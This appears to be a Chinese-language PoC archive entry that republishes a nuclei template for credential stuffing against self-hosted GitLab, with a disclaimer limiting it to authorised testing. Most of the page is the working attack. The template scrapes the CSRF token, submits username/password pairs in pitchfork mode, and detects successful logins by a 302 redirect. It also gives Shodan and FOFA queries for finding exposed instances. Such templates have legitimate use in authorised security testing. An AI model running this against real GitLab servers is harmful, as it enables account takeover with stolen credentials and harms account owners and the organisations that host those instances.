---
title: 'gitlab-login-check-self-hosted: Gitlab Login Check Self Hosted'
cve: ''
severity: 高危
type: ''
vendor: gitlab
product: gitlab login check self hosted
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/gitlab-login-check-self-hosted.yaml
biupoc_url: https://poc.biu.life/ti/J2LsJT3bXqqGtd4cPH0s5iG-c3GN-WvzXgLtc03agYoi7NPsV_3pwayhxhWMp3aD80W2jCLTVrNW74fB_ZTXmVawEkvl1Sj-o2k
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/gitlab-login-check-self-hosted.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://github.com/projectdiscovery/nuclei-templates/issues/11655
- https://nuclei-templates.com/vulnerability/dast/
- https://www.linkedin.com/posts/projectdiscovery_how-to-use-nuclei-to-create-a-credential-activity-7300948910959644672-ZkTS
---

# gitlab-login-check-self-hosted: Gitlab Login Check Self Hosted

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J2LsJT3bXqqGtd4cPH0s5iG-c3GN-WvzXgLtc03agYoi7NPsV_3pwayhxhWMp3aD80W2jCLTVrNW74fB_ZTXmVawEkvl1Sj-o2k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：gitlab login check self hosted
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid login on self hosted GitLab instance.

## PoC

```yaml
id: gitlab-login-check-self-hosted

info:
  name: Gitlab Login Check Self Hosted
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid login on self hosted GitLab instance.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 2
    shodan-query: product:"GitLab Self-Managed"
    fofa-query: product="GitLab"
  tags: creds-stuffing,login-check,self-hosted,gitlab,vuln
variables:
  username: "{{username}}"
  password: "{{password}}"

http:
  - raw:
      - |
        GET /users/sign_in HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /users/sign_in HTTP/1.1
        Host: {{Hostname}}
        Cache-Control: max-age=0
        Origin: {{BaseURL}}
        DNT: 1
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}/users/sign_in
        Accept-Language: en-US,en;q=0.9,de;q=0.8

        authenticity_token={{url_encode(authenticity_token)}}&user%5Blogin%5D={{username}}&user%5Bpassword%5D={{password}}&user%5Bremember_me%5D=0

    attack: pitchfork

    extractors:
      - type: regex
        part: body
        internal: true
        name: authenticity_token
        group: 1
        regex:
          - '"/users/sign_in".*?authenticity_token"\s+value="([^"]+)"'

      - type: dsl
        dsl:
          - username
          - password
    matchers:
      - type: dsl
        dsl:
          - status_code_2 == 302
          - '!contains(to_lower(body_2), "invalid login")'
        condition: and
# digest: 490a004630440220017ed9316f88a6e507682d3e753f559c54aca3fa68638fc07fb442b6b6ceb8cd02205b657bc5cca482a2870002c8439761c7bd001b0424f93c653312264f8e4860ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitlab-login-check-self-hosted-gitlab-login-check-self-hosted.yaml`](../../pocs/2025/2025_gitlab-login-check-self-hosted-gitlab-login-check-self-hosted.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/gitlab-login-check-self-hosted.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://github.com/projectdiscovery/nuclei-templates/issues/11655
- https://nuclei-templates.com/vulnerability/dast/
- https://www.linkedin.com/posts/projectdiscovery_how-to-use-nuclei-to-create-a-credential-activity-7300948910959644672-ZkTS
